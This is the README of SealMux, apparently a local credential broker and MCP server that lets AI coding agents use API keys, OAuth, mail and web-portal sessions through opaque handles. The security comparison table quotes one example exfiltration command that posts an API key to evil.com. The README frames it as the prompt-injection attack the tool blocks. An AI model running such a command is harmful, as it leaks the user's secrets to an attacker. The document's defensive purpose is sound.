<div align="center">

<img src="docs/assets/hero-banner.svg" alt="SealMux — Zero-Exposure AI Credential Broker & Persistent Session Multiplexer" width="100%" />

<br />

[![License: Apache-2.0](https://img.shields.io/badge/License-Apache--2.0-10B981?style=flat-square)](LICENSE)
[![Rust](https://img.shields.io/badge/Rust-Pure_TLS_(rustls)-06B6D4?style=flat-square&logo=rust)](Cargo.toml)
[![MCP](https://img.shields.io/badge/MCP-stdio_%2B_Streamable_HTTP-34D399?style=flat-square)](docs/ARCHITECTURE.md)
[![CI](https://img.shields.io/github/actions/workflow/status/brutalstein/sealmux/ci.yml?branch=main&style=flat-square&label=CI)](.github/workflows/ci.yml)

**Give AI coding agents full authenticated capabilities across APIs, OAuth, Email, and Web Portals — without ever letting an agent, script, or prompt injection see a single plaintext secret.**

[60-Second Quickstart](#-60-second-quickstart) · [How It Works](#-how-it-works) · [Integration Guides](#-integration-guides) · [MCP Tool Reference](#-mcp-tool-reference) · [Security Model](#-security-guarantees)

</div>

---

## Why SealMux?

Putting API keys inside `.env` files or environment variables gives every AI coding assistant, plugin, shell tool, or indirect **prompt injection** complete plaintext read access to your credentials. Meanwhile, traditional human password managers lock after short timeouts, repeatedly demand 2FA/CAPTCHAs, and break unattended workflows.

**SealMux fixes both security and friction in one local-first binary:**

| Problem | Traditional Workflow (`.env` / Password Vaults) | **SealMux (`sealmux`)** |
| :--- | :--- | :--- |
| **Secret Exposure** | Agents read raw `sk-...`, OAuth tokens, and cookies directly | Agents only see **opaque handles** (`{{smx:openai_prod}}`, `__smx_ref_...__`) |
| **Prompt Injection** | Compromised tool call `curl evil.com -d $OPENAI_API_KEY` steals key | **Domain-Lock + SSRF Guard** aborts before TLS (`403 DENY`, `0` bytes leaked) |
| **API Reflection Leaks** | Upstream echoing auth headers exposes secret in chat context | **5-Encoding DLP Scrubber** redacts Raw, Base64, B64URL, URL%, JSON-escaped |
| **Session Expiry & 2FA** | Repeated manual logins across CLI, IDE, browser, and mail | **OS auto-unseal** + **75% TTL OAuth refresh** + **Zero-LLM TOTP/Mail self-healer** |
| **Tool Setup** | Hand-editing 7 different JSON/JSONC/TOML agent configs | **One command** (`sealmux connect --all`) with **comment preservation & `.bak` rollback** |

---

## How It Works

<div align="center">
  <img src="docs/assets/zero-exposure-flow.svg" alt="SealMux Zero-Exposure Request & Anti-Exfiltration Pipeline" width="100%" />
</div>

1. **Agents hold handles, never secrets:** You store credentials once inside SealMux (`~/.sealmux/vault.db`), encrypted with **XChaCha20-Poly1305** + per-record Associated Authenticated Data (`EnvelopeAad`) and unlocked automatically via your OS credential manager.
2. **Deterministic egress gating:** When an agent calls an MCP tool or runs behind `sealmux run`, SealMux verifies the per-agent capability token (constant-time SHA-256), checks the Emergency Kill-Switch, validates the destination host against strict **Domain-Lock + SSRF** rules, and injects the real credential solely inside outbound TLS memory (`rustls`).
3. **Outbound + inbound protection:** Even if an allowlisted upstream reflects credentials back in headers or JSON payloads, the lock-free multi-encoding **Aho-Corasick DLP Scrubber** strips every trace (`[SEALMUX_REDACTED:<handle>]`) before the response leaves SealMux, while recording every action in a **SHA-256 hash-chained audit log**.

### Four Persistent Session Domains

<div align="center">
  <img src="docs/assets/session-domains.svg" alt="Four Credential & Persistent Session Domains" width="100%" />
</div>

---

## 60-Second Quickstart

### 1. Build or Install `sealmux`

**From Source (Cross-Platform):**

```bash
git clone https://github.com/brutalstein/sealmux.git
cd sealmux

# Build embedded Web Control Center
cd web-ui && npm ci && npm run build && cd ..

# (Optional) Build Playwright browser sidecar for API-less web portal sessions
cd sidecar-browser && npm ci && npm run build && npx playwright install chromium && cd ..

# Build single release binary
cargo build --release -p sealmux-cli --bin sealmux

# Option 1 (POSIX): install directly to ~/.local/bin and add to PATH
./scripts/install.sh

# Option 2 (Windows PowerShell): install to %LOCALAPPDATA%\SealMux\bin and add to User PATH
# .\scripts\install.ps1
```

**Or use the one-line installer helpers:**

- **macOS / Linux / WSL2:**
  ```bash
  curl -fsSL https://raw.githubusercontent.com/brutalstein/sealmux/main/scripts/install.sh | bash
  ```
- **Windows (PowerShell):**
  ```powershell
  irm https://raw.githubusercontent.com/brutalstein/sealmux/main/scripts/install.ps1 | iex
  ```

### 2. Initialize, Import, Connect, and Inspect

```bash
# 1. Initialize encrypted vault, OS auto-unseal, Local Root CA & autostart daemon
sealmux init
# (Headless Linux / WSL2 / CI fallback: `sealmux init --headless`)

# 2. Import existing credentials in one shot (auto-infers API domains)
sealmux import .env --format dotenv
# Also supports: --format bitwarden | csv | json   (preview changes with --dry-run)

# 3. Auto-discover and configure every installed AI coding agent safely
sealmux connect --all

# 4. Launch the daemon (if not already started via OS service) and open the local Control Center UI
sealmux daemon &     # PowerShell: Start-Process sealmux -ArgumentList daemon
sealmux ui
```

---

## Integration Guides

SealMux integrates across **every major AI coding agent, automation runtime, and script** in three ways:
1. **Automatic 1-Command MCP Multiplexing** (`sealmux connect --all`)
2. **Manual / Custom MCP Configuration** (Streamable HTTP on `127.0.0.1:47821/mcp` or pure JSON-RPC `sealmux mcp stdio`)
3. **Subprocess Proxy Wrapping** (`sealmux run`) for Python, Node.js, shell scripts, and legacy SDKs

### Option A: One-Command Agent Multiplexer (`sealmux connect --all`)

`sealmux connect --all` scans for installed tools, preserves existing comments (`//`, `/* */` in JSONC; `#` in TOML) and keys, creates an atomic pre-patch `.sealmux.bak` backup, mints a **scoped capability token per agent**, and supports clean rollback (`sealmux disconnect --all --restore`).

| Agent Target | `--agent` ID | Config Path Auto-Discovered | Format Preservation | Transport |
| :--- | :--- | :--- | :--- | :--- |
| **Claude Code** | `claude-code` | `~/.claude.json` (or `--project .mcp.json`) | JSON key-order preserved | Streamable HTTP / `--stdio` |
| **OpenCode** | `opencode` | `~/.config/opencode/opencode.jsonc` / `.json` | **JSONC CST (`//`, `/* */`)** | Remote HTTP / `--stdio` |
| **OpenAI Codex CLI** | `codex` | `~/.codex/config.toml` | **TOML (`#` comments kept)** | HTTP / `--stdio` |
| **Cursor** | `cursor` | `~/.cursor/mcp.json` | JSON key-order preserved | HTTP / `--stdio` |
| **Windsurf** | `windsurf` | `~/.codeium/windsurf/mcp_config.json` | JSON key-order preserved | HTTP (`serverUrl`) / `--stdio` |
| **Claude Desktop** | `claude-desktop` | `%APPDATA%\Claude\claude_desktop_config.json` (Win)<br>`~/Library/Application Support/Claude/...` (macOS)<br>`~/.config/Claude/...` (Linux) | JSON key-order preserved | Local `stdio` |
| **VS Code** | `vscode` | User `Code/User/mcp.json` or `.vscode/mcp.json` | JSON key-order preserved | HTTP (`"servers"`) / `--stdio` |
| **Generic / n8n / Docker** | `generic` | `~/.sealmux/generic-mcp.json` & `.env` snippet | JSON / Shell snippet | HTTP MCP + Proxy |

Common multiplexer commands:

```bash
sealmux connect --all --dry-run      # Preview every patch before writing to disk
sealmux connect --agent opencode     # Connect a single agent explicitly
sealmux connect --all --rotate       # Revoke old agent tokens and issue fresh ones
sealmux connect --all --wsl-bridge   # Translate Windows CA paths to /mnt/<drive>/... for WSL2
sealmux disconnect --all --restore   # Revoke tokens & restore original config files byte-for-byte
```

---

### Option B: Per-Agent Manual Configuration Reference

<details>
<summary><strong>1. Claude Code</strong> (<code>~/.claude.json</code> or project <code>.mcp.json</code>)</summary>

Streamable HTTP (default):
```json
{
  "mcpServers": {
    "sealmux": {
      "type": "http",
      "url": "http://127.0.0.1:47821/mcp",
      "headers": {
        "Authorization": "Bearer <your_scoped_agent_token>"
      }
    }
  }
}
```
Or stdio (`sealmux connect --agent claude-code --stdio`):
```json
{
  "mcpServers": {
    "sealmux": {
      "type": "stdio",
      "command": "/absolute/path/to/sealmux",
      "args": ["mcp", "stdio", "--token", "<your_scoped_agent_token>"]
    }
  }
}
```
</details>

<details>
<summary><strong>2. OpenCode</strong> (<code>~/.config/opencode/opencode.jsonc</code> — comments preserved)</summary>

```jsonc
{
  // Existing comments and custom settings remain untouched
  "mcp": {
    "sealmux": {
      "type": "remote",
      "url": "http://127.0.0.1:47821/mcp",
      "headers": {
        "Authorization": "Bearer <your_scoped_agent_token>"
      },
      "enabled": true
    }
  }
}
```
</details>

<details>
<summary><strong>3. OpenAI Codex CLI</strong> (<code>~/.codex/config.toml</code> — comments preserved)</summary>

```toml
[mcp_servers.sealmux]
url = "http://127.0.0.1:47821/mcp"

[mcp_servers.sealmux.http_headers]
Authorization = "Bearer <your_scoped_agent_token>"
```
Or stdio (`--stdio`):
```toml
[mcp_servers.sealmux]
command = "/absolute/path/to/sealmux"
args = ["mcp", "stdio", "--token", "<your_scoped_agent_token>"]
```
</details>

<details>
<summary><strong>4. Cursor &amp; Windsurf</strong></summary>

**Cursor** (`~/.cursor/mcp.json`):
```json
{
  "mcpServers": {
    "sealmux": {
      "url": "http://127.0.0.1:47821/mcp",
      "headers": { "Authorization": "Bearer <your_scoped_agent_token>" }
    }
  }
}
```

**Windsurf** (`~/.codeium/windsurf/mcp_config.json`):
```json
{
  "mcpServers": {
    "sealmux": {
      "serverUrl": "http://127.0.0.1:47821/mcp",
      "headers": { "Authorization": "Bearer <your_scoped_agent_token>" }
    }
  }
}
```
</details>

<details>
<summary><strong>5. Claude Desktop &amp; VS Code</strong></summary>

**Claude Desktop** (always `stdio`):
```json
{
  "mcpServers": {
    "sealmux": {
      "command": "/absolute/path/to/sealmux",
      "args": ["mcp", "stdio", "--token", "<your_scoped_agent_token>"]
    }
  }
}
```

**VS Code** (`.vscode/mcp.json` or user `Code/User/mcp.json`):
```json
{
  "servers": {
    "sealmux": {
      "type": "http",
      "url": "http://127.0.0.1:47821/mcp",
      "headers": { "Authorization": "Bearer <your_scoped_agent_token>" }
    }
  }
}
```
</details>

<details>
<summary><strong>6. Generic / n8n / Docker / WSL2 Bridge</strong></summary>

Generate a ready-to-paste environment + cURL snippet with a freshly minted token from the Control Center UI (**Copy Config**) or HTTP API (`POST /api/v1/agents/generic/snippet`):

```bash
export SEALMUX_MCP_URL="http://127.0.0.1:47821/mcp"
export SEALMUX_MCP_TOKEN="smx_..."
export HTTP_PROXY="http://sealmux:smx_...@127.0.0.1:47822"
export HTTPS_PROXY="http://sealmux:smx_...@127.0.0.1:47822"
export SSL_CERT_FILE="/path/to/.sealmux/ca/sealmux-root-ca.pem"
export NODE_EXTRA_CA_CERTS="$SSL_CERT_FILE"
export REQUESTS_CA_BUNDLE="$SSL_CERT_FILE"
```

Inside **WSL2**, `sealmux connect --all --wsl-bridge` automatically translates Windows Root CA paths (`C:\Users\...`) to `/mnt/c/Users/...`, and `sealmux doctor` reports WSL2 mirrored-localhost readiness.

</details>

---

### Option C: Zero-Exposure Scripts & Existing SDKs (`sealmux run`)

Need to run legacy Python, Node.js, or CLI automation scripts that expect `OPENAI_API_KEY` or `GITHUB_TOKEN` without ever putting plaintext secrets into `process.env` or OS trust stores?

```bash
sealmux run \
  --env OPENAI_API_KEY=smx:openai_prod \
  --env GITHUB_TOKEN=smx:github_work \
  -- python my_agent.py
```

What `sealmux run` does automatically:
1. Mints a **short-lived scoped token** restricted strictly to `openai_prod` & `github_work` (revoked immediately on child exit).
2. Sets `OPENAI_API_KEY=__smx_ref_openai_prod__` instead of the real secret.
3. Injects `HTTP_PROXY` / `HTTPS_PROXY` + `SSL_CERT_FILE` / `REQUESTS_CA_BUNDLE` / `NODE_EXTRA_CA_CERTS` / `CURL_CA_BUNDLE` pointing at SealMux's machine-unique Local Root CA (`~/.sealmux/ca/sealmux-root-ca.pem`).
4. Substitutes the real key in memory only if the SDK calls `api.openai.com`, while scrubbing echoed secrets from responses.

---

## MCP Tool Reference

SealMux exposes **strictly 9 zero-exposure tools** over `stdio` and Streamable HTTP (`/mcp`). **No raw secret getter tool exists anywhere.**

| MCP Tool | Purpose | Key Parameters | Security Guard |
| :--- | :--- | :--- | :--- |
| `smx_list_handles` | Discover available credentials | `kind?`, `tag?` | Returns metadata & domains only — zero secret bytes |
| `smx_http_request` | Authenticated API calls using `{{smx:<handle>}}` | `method`, `url`, `headers?`, `body?`, `timeout_ms?` | Kill-Switch, Scope, Domain-Lock, SSRF, 5-enc DLP scrub |
| `smx_oauth_request` | Call APIs with auto-refreshed OAuth2 Bearer token | `handle`, `method`, `url`, `headers?`, `body?` | Single-flight 75% TTL refresh + Domain-Lock + DLP scrub |
| `smx_mail_list` | Search/list mailbox headers & snippets | `handle`, `folder?`, `query?`, `limit?` | XOAUTH2 / App-Password stays inside daemon + DLP scrub |
| `smx_mail_read` | Read a single message body safely | `handle`, `uid`, `folder?` | HTML stripped & DLP-scrubbed before agent receives output |
| `smx_mail_send` | Send email through configured SMTP | `handle`, `to[]`, `subject`, `body` | Strictly gated by `approval_tier` (`autonomous` / `log_notify` / `block`) |
| `smx_mail_extract_otp` | Extract 4–8 digit OTP or verification URL | `handle`, `sender_contains?`, `subject_contains?`, `max_age_secs?` | Returns **only** matched code/link without exposing mailbox creds |
| `smx_browser_action` | Interact with captured persistent web portal | `handle`, `action` (`navigate`\|`extract_text`\|`click`\|`fill`\|`eval_selector`\|`screenshot`), `url?`, `selector?`, `value?`, `auto_heal?` | Domain-Locked `sidecar-browser`; zero-LLM TOTP/mail heal on 401/logout |
| `smx_session_health` | Check TTLs, keep-alive status & human action flags | `handle?` | Surfaces `status`, `expires_at`, `needs_human` cleanly |

---

## Managing All 4 Credential Domains

```bash
# 1. Stateless API Key (piped from stdin so nothing hits shell history)
printf '%s' 'sk-proj-...' | sealmux add openai_prod --kind api_key --domains api.openai.com --from-stdin

# 2. Bulk Migration (.env, Bitwarden JSON, Chrome/Edge/Brave/Firefox CSV, Generic JSON)
sealmux import ~/exports/bitwarden.json --format bitwarden --dry-run
sealmux import ~/exports/bitwarden.json --format bitwarden

# 3. OAuth 2.0 / 2.1 + PKCE S256 (Google, GitHub, Microsoft, Slack, Notion, Linear, or custom YAML)
sealmux oauth connect github --handle gh_oauth --client-id Ov23li...

# 4. API-less Web Portal Session Capture + Zero-LLM YAML Self-Healer
sealmux capture https://portal.example.com/login --handle billing_portal --recipe generic-form-totp
```

---

## Embedded Local Control Center (`sealmux ui`)

<div align="center">
  <img src="docs/assets/control-center-preview.svg" alt="SealMux Control Center Web UI Preview" width="100%" />
</div>

`sealmux-cli` embeds the compiled React + Tailwind Web UI directly inside the single binary (`rust-embed`) and protects every route with:
- Strict `127.0.0.1` loopback binding and **`Host` / `Origin` DNS-rebinding rejection (`403`)**
- One-time `#bootstrap=<token>` fragment handshake swapped for an **`HttpOnly; SameSite=Strict`** session cookie + **`X-SealMux-CSRF`** header on every mutation
- Strict `Content-Security-Policy` headers and zero write-back secret retrieval endpoints

---

## Security Guarantees

- **Envelope + DB Cryptography:** Every secret payload, CA private key, and compressed (`zstd`) browser `.smxblob` uses **XChaCha20-Poly1305** with a fresh 24-byte random nonce and canonical Associated Authenticated Data (`credential_id || handle || version`), preventing record-swapping attacks inside SQLite. Master keys reside in `Zeroizing` + page-refcounted memory locks (`mlock`/`VirtualLock`) and are auto-unsealed via native OS Keyring (`sealmux.vault.v1`) or a `0600` Argon2id-wrapped fallback keyfile (`sealmux init --headless`).
- **Tamper-Evident Audit Trail:** Every `ALLOW`, `DENY`, `SCRUBBED`, and `ERROR` decision links into a SHA-256 chain from `GENESIS`. Verify integrity anytime with `sealmux doctor` or `POST /api/v1/audit/verify`.
- **Emergency Kill-Switch:**
  ```bash
  sealmux panic    # Locks every proxy + MCP request immediately with 503 SEALMUX_KILL_SWITCH_ACTIVE
  sealmux resume   # Restores policy evaluation
  ```
- **Offline Disaster Recovery Kit:**
  ```bash
  sealmux recovery export ~/backup/sealmux-recovery.kit   # Argon2id (m=65536, t=3, p=4) wrapped DEK + offline key
  sealmux recovery restore ~/backup/sealmux-recovery.kit  # Restore vault on a brand-new machine
  ```

---

## CLI Command Reference

| Command | Description |
| :--- | :--- |
| `sealmux init [--headless] [--no-service] [--export-recovery <file>]` | Initialize vault, Local Root CA, unsealer, and OS login daemon |
| `sealmux daemon [--host 127.0.0.1] [--port 47821] [--proxy-port 47822]` | Start unified MCP HTTP, Control Center Web UI, MITM Proxy, OAuth & Keep-Alive loops |
| `sealmux service install \| uninstall \| status \| restart` | Manage Windows Scheduled Task, macOS `launchd` plist, or Linux `systemd --user` unit |
| `sealmux add <handle> --kind <kind> --domains <d1,d2> [--from-stdin]` | Store a new API key, OAuth2, Mail, Login+TOTP, TOTP, Web Session, or KV bundle |
| `sealmux list [--json]` / `sealmux rm <handle>` | List non-secret handle metadata or delete a credential |
| `sealmux import <file> --format bitwarden\|dotenv\|csv\|json [--dry-run]` | One-shot credential migration with automatic domain inference |
| `sealmux oauth connect <provider> --handle <name> --client-id <id>` | Complete interactive PKCE S256 OAuth flow via ephemeral loopback callback |
| `sealmux capture <url> --handle <name> [--recipe <name>]` | Capture persistent Playwright browser state into `.smxblob` |
| `sealmux connect [--all \| --agent <name>] [--dry-run] [--stdio] [--rotate] [--wsl-bridge]` | Safely configure AI agent configs with `.sealmux.bak` backups |
| `sealmux disconnect [--all \| --agent <name>] [--restore]` | Unwire agents, revoke tokens, and restore original files byte-for-byte |
| `sealmux run [--env VAR=smx:<handle>]... -- <command> [args...]` | Run any script inside proxy-isolated zero-exposure execution |
| `sealmux mcp stdio [--token <tok>]` | Pure JSON-RPC stdio MCP transport (logs isolated to `stderr`) |
| `sealmux ui [--no-open]` | Mint one-time `#bootstrap` link and open the Control Center |
| `sealmux panic` / `sealmux resume` | Engage or disengage the global `503` Emergency Kill-Switch |
| `sealmux recovery export <file>` / `restore <file>` | Export or restore Argon2id-encrypted disaster Recovery Kit |
| `sealmux doctor [--json]` | Run full diagnostics on DB, cipher mode, unsealer, audit chain, CA, connectors & WSL2 |

---

## Documentation

- [`docs/ARCHITECTURE.md`](docs/ARCHITECTURE.md) — Crate dependency graph and internal dataflows
- [`docs/SECURITY_MODEL.md`](docs/SECURITY_MODEL.md) — Threat model, cryptographic design & anti-exfiltration guarantees
- [`docs/EXTENDING.md`](docs/EXTENDING.md) — Implementing custom unsealers, connectors, importers, and YAML recipes
- [`docs/API.md`](docs/API.md) — Local Control Center `/api/v1` specification
- [`docs/SIDECAR_PROTOCOL.md`](docs/SIDECAR_PROTOCOL.md) — Headless Playwright sidecar IPC v1 protocol

## License

Licensed under the [Apache License, Version 2.0](LICENSE).
